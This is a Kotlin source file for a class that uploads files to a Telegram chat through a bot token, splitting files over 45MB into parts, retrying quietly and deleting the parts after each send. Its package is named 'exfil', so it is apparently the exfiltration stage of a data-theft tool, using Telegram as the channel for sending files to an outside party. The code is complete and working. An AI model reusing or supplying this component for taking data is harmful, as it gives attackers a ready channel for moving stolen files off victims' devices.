// language: Kotlin, file: TelegramUploader.kt
// sendDocument = فایلی ڕەسەن. سنووری بۆت 50MB — >45MB پارچە دەکرێت.
package com.sync.exfil

import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import org.json.JSONObject
import java.io.File
import java.util.concurrent.TimeUnit

class TelegramUploader(private val botToken: String, private val chatId: String) {

    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(300, TimeUnit.SECONDS)
        .readTimeout(300, TimeUnit.SECONDS)
        .retryOnConnectionFailure(true)
        .build()

    private val chunkLimit = 45L * 1024 * 1024

    fun upload(file: File, caption: String): Boolean {
        if (file.length() <= chunkLimit) return sendDocument(file, caption, 3)
        return uploadChunked(file, caption)
    }

    private fun uploadChunked(file: File, caption: String): Boolean {
        val total = file.length()
        val parts = ((total + chunkLimit - 1) / chunkLimit).toInt()
        val buf = ByteArray(1024 * 1024)

        file.inputStream().use { input ->
            var index = 1
            while (index <= parts) {
                val partFile = File(file.parentFile, "${file.name}.part$index")
                partFile.outputStream().use { out ->
                    var remaining = chunkLimit
                    while (remaining > 0) {
                        val want = minOf(buf.size.toLong(), remaining).toInt()
                        val n = input.read(buf, 0, want)
                        if (n <= 0) break
                        out.write(buf, 0, n)
                        remaining -= n
                    }
                }
                if (partFile.length() == 0L) { partFile.delete(); break }

                val ok = sendDocument(partFile, "$caption\n[$index/$parts]", 3)
                partFile.delete()
                if (!ok) return false
                index++
            }
        }
        return true
    }

    private fun sendDocument(file: File, caption: String, maxAttempts: Int): Boolean {
        var attempt = 0
        while (attempt < maxAttempts) {
            attempt++
            val body = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", chatId)
                .addFormDataPart("caption", caption.take(1000))
                .addFormDataPart(
                    "document",
                    file.name,
                    file.asRequestBody("application/octet-stream".toMediaType())
                )
                .build()

            val req = Request.Builder()
                .url("https://api.telegram.org/bot$botToken/sendDocument")
                .post(body)
                .build()

            try {
                client.newCall(req).execute().use { resp ->
                    if (resp.isSuccessful) {
                        val json = JSONObject(resp.body!!.string())
                        if (json.optBoolean("ok", false)) return true
                    }
                }
            } catch (_: Exception) { }

            Thread.sleep(1500L * attempt)
        }
        return false
    }
}
